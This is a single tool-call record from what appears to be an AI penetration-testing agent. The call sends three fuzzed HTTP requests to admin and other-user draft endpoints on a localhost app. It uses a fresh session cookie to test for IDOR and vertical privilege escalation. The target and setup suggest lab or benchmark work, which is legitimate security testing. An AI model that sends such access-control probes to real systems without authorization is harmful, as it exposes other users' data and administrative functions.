# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用刚登录下发的 session 立即在同批次发送三条受保护请求，测试 IDOR 与垂直越权是否在此会话下成立","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"admin_draft","max-requests":3,"packet":"GET {{list(/admin/drafts|/raideruser01/drafts|/edit_draft/1)}} HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimQqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axT2NA.UR4HJ2n47wVGykCMSrt8-9PdUls\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"identifier":"a16_three_packet_with_fresh_session"}
```

